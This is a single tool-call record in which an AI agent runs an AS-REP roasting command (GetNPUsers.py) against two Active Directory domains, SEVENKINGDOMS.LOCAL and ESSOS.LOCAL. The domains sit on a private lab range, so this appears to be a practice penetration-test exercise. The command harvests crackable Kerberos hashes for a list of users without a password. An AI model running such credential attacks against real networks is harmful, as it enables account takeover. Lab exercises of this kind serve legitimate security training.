# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"echo '=== SEVENKINGDOMS.LOCAL @ .10 ==='; GetNPUsers.py 'SEVENKINGDOMS.LOCAL/' -dc-ip 192.168.56.10 -usersfile /tmp/users.txt -no-pass -format hashcat 2\u003e\u00261 | grep -v Cryptography | head -45; echo; echo '=== ESSOS.LOCAL @ .12 ==='; GetNPUsers.py 'ESSOS.LOCAL/' -dc-ip 192.168.56.12 -usersfile /tmp/users.txt -no-pass -format hashcat 2\u003e\u00261 | grep -v Cryptography | head -45","timeout":240},"identifier":"getnpusers_other_realms"}
```

